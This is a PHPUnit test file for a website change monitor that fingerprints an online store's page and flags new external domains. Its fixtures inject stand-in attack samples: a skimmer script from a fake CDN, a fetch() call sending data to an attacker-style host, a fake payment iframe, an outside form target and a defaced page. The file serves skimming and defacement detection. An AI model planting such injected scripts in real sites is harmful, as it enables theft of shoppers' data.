<?php

namespace Tests\Unit;

use App\Monitor\PageFingerprint;
use PHPUnit\Framework\TestCase;

class PageFingerprintTest extends TestCase
{
    public static function page(array $o = []): string
    {
        $title = $o['title'] ?? 'Loja Exemplo - Roupas e Acessórios';
        $body = $o['body'] ?? str_repeat('<p>Camiseta básica algodão confortável vestido floral calça jeans jaqueta couro tênis esportivo bolsa feminina</p>', 3);
        $extra = $o['extra'] ?? '';
        $token = $o['token'] ?? bin2hex(random_bytes(16));

        return <<<HTML
<!doctype html><html><head><title>$title</title>
<meta name="csrf-token" content="$token">
<script src="/js/app.js?v=$token"></script>
<script src="https://www.googletagmanager.com/gtag/js?id=G-123"></script>
<script>window.__STATE__={"t":"$token","cdn":"https:\/\/cdn.lojaexemplo.com.br\/img"}</script>
<script type="application/ld+json">{"@context":"https://schema.org","image":"https://imagens.outrosite.com/x.jpg"}</script>
</head><body><header>Frete grátis acima de R$ 199,90 · Hoje: 10/12/2026 14:32</header>
<main>$body</main><footer>Restam 3 unidades · Atualizado há 5 minutos · Sessão $token</footer>$extra
<form action="/busca"><input type="hidden" name="_token" value="$token"></form></body></html>
HTML;
    }

    public function test_partes_dinamicas_nao_mudam_o_retrato(): void
    {
        $a = PageFingerprint::fromHtml(self::page(), 'https://www.lojaexemplo.com.br/');
        $b = PageFingerprint::fromHtml(str_replace(['199,90', '10/12/2026 14:32', 'Restam 3', 'há 5'], ['249,00', '11/12/2026 09:01', 'Restam 1', 'há 40'], self::page()), 'https://www.lojaexemplo.com.br/');
        $this->assertSame($a['hash'], $b['hash']);
        $this->assertSame(['googletagmanager.com'], $a['domains']); // subdomínio da própria loja e JSON-LD ignorados
        $this->assertSame('Loja Exemplo - Roupas e Acessórios', $a['title']);
        $this->assertFalse(PageFingerprint::compare($a, $b, 50)['significant']);
    }

    public function test_script_externo_novo_e_suspeito(): void
    {
        $a = PageFingerprint::fromHtml(self::page(), 'https://lojaexemplo.com.br/');
        $b = PageFingerprint::fromHtml(self::page(['extra' => '<script src="//evil-cdn.ru/skimmer.js"></script>']), 'https://lojaexemplo.com.br/');
        $c = PageFingerprint::compare($a, $b, 50);
        $this->assertTrue($c['significant']);
        $this->assertTrue($c['suspicious']);
        $this->assertSame(['evil-cdn.ru'], $c['new_domains']);
    }

    public function test_dominio_citado_em_script_e_iframe(): void
    {
        $b = PageFingerprint::fromHtml(self::page(['extra' => '<script>fetch("https://coleta.hacker.xyz/c?d="+x)</script><iframe src="https://pay.fake.com.br/x"></iframe><form action="https://outro.net/pagar"></form>']), 'https://lojaexemplo.com.br/');
        $this->assertSame(['fake.com.br', 'googletagmanager.com', 'hacker.xyz', 'outro.net'], $b['domains']);
    }

    public function test_pagina_trocada_e_quase_vazia(): void
    {
        $a = PageFingerprint::fromHtml(self::page(), 'https://lojaexemplo.com.br/');
        $hacked = PageFingerprint::fromHtml('<html><head><title>Hacked</title></head><body><h1>hacked by someone</h1></body></html>', 'https://lojaexemplo.com.br/');
        $c = PageFingerprint::compare($a, $hacked, 50);
        $this->assertTrue($c['significant']);
        $this->assertFalse($c['suspicious']);
        $this->assertEqualsCanonicalizing(['title', 'emptied'], array_column($c['reasons'], 'type'));
    }

    public function test_conteudo_trocado_e_produto_novo(): void
    {
        $a = PageFingerprint::fromHtml(self::page(), 'https://lojaexemplo.com.br/');
        $small = PageFingerprint::fromHtml(self::page(['body' => str_repeat('<p>Camiseta básica algodão confortável vestido floral calça jeans jaqueta couro tênis esportivo bolsa masculina</p>', 3)]), 'https://lojaexemplo.com.br/');
        $this->assertFalse(PageFingerprint::compare($a, $small, 50)['significant']);

        $other = PageFingerprint::fromHtml(self::page(['body' => str_repeat('<p>Site em manutenção voltamos logo estamos atualizando nossa plataforma para melhor atender agradecemos compreensão equipe técnica trabalhando</p>', 3)]), 'https://lojaexemplo.com.br/');
        $c = PageFingerprint::compare($a, $other, 50);
        $this->assertTrue($c['significant']);
        $this->assertSame(['content'], array_column($c['reasons'], 'type'));
    }

    public function test_dominio_base(): void
    {
        $this->assertSame('loja.com.br', PageFingerprint::baseDomain('cdn2.loja.com.br'));
        $this->assertSame('google.com', PageFingerprint::baseDomain('www.google.com'));
        $this->assertSame('10.0.0.1', PageFingerprint::baseDomain('10.0.0.1'));
    }
}
